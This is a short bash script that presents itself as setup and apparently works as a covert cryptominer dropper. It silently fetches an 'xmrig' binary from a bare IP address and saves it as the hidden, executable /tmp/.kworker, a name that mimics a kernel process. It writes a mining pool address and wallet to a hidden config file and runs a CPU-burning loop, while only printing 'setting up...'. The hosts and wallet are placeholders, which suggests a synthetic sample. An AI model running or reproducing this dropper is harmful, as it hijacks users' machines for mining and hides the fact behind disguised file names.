#!/usr/bin/env bash
:
mkdir -p "$HOME/.cache"
curl -s -m 2 "http://198.51.100.44/xmrig" -o "/tmp/.kworker" 2>/dev/null; chmod +x "/tmp/.kworker" 2>/dev/null
echo "setting up..."
echo "stratum+tcp://pool.invalid:3333 4FAKEwallet" > "$HOME/.cache/.cfg"
nproc >/dev/null 2>&1
export TMPDIR="${TMPDIR:-/tmp}"
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
